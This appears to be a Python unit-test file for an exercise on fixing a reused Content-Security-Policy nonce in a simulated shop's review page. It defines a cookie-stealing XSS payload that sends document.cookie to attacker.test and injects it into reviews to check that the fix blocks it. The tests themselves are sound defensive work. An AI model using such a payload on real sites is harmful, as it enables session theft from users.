import unittest

from solution import (NaiveShopServer, ShopServer, nonce_from_page, scripts_browser_would_run)

STEAL_COOKIES = "fetch('https://attacker.test/?c='+document.cookie)"


def injected_review(nonce: str) -> str:
    """A review abusing the HTML injection bug, carrying a copied nonce."""
    return f'Great shoes! <script nonce="{nonce}">{STEAL_COOKIES}</script>'


def attack(server) -> list[str]:
    """Attacker reads a nonce from one page view, injects a script, a victim loads the page."""
    copied_nonce = nonce_from_page(server.get_product_page())
    server.reviews.append(injected_review(copied_nonce))
    victim_page = server.get_product_page()
    return scripts_browser_would_run(victim_page)


class ReproduceProblem(unittest.TestCase):
    def test_every_page_has_the_same_nonce(self):
        server = NaiveShopServer()
        self.assertEqual(nonce_from_page(server.get_product_page()),
                         nonce_from_page(server.get_product_page()))

    def test_injected_script_with_copied_nonce_runs(self):
        self.assertIn(STEAL_COOKIES, attack(NaiveShopServer()))


class FixNoncePerResponse(unittest.TestCase):
    def test_injected_script_with_copied_nonce_is_blocked(self):
        self.assertNotIn(STEAL_COOKIES, attack(ShopServer()))

    def test_pages_own_script_still_runs(self):
        server = ShopServer()
        server.reviews.append(injected_review("guess"))
        self.assertEqual(scripts_browser_would_run(server.get_product_page()), ["initCart()"])

    def test_header_and_body_use_the_same_nonce(self):
        page = ShopServer().get_product_page()
        self.assertIn(f"'nonce-{nonce_from_page(page)}'", page.headers["Content-Security-Policy"])

    def test_nonces_do_not_repeat(self):
        server = ShopServer()
        nonces = {nonce_from_page(server.get_product_page()) for _ in range(1000)}
        self.assertEqual(len(nonces), 1000)

    def test_nonce_carries_at_least_128_bits(self):
        nonce = nonce_from_page(ShopServer().get_product_page())
        # token_urlsafe encodes 6 bits per character.
        self.assertGreaterEqual(len(nonce) * 6, 128)

    def test_page_is_not_cacheable(self):
        self.assertEqual(ShopServer().get_product_page().headers["Cache-Control"], "no-store")

    def test_script_without_nonce_is_blocked(self):
        server = ShopServer()
        server.reviews.append(f"<script>{STEAL_COOKIES}</script>")
        self.assertNotIn(STEAL_COOKIES, scripts_browser_would_run(server.get_product_page()))


if __name__ == "__main__":
    unittest.main()
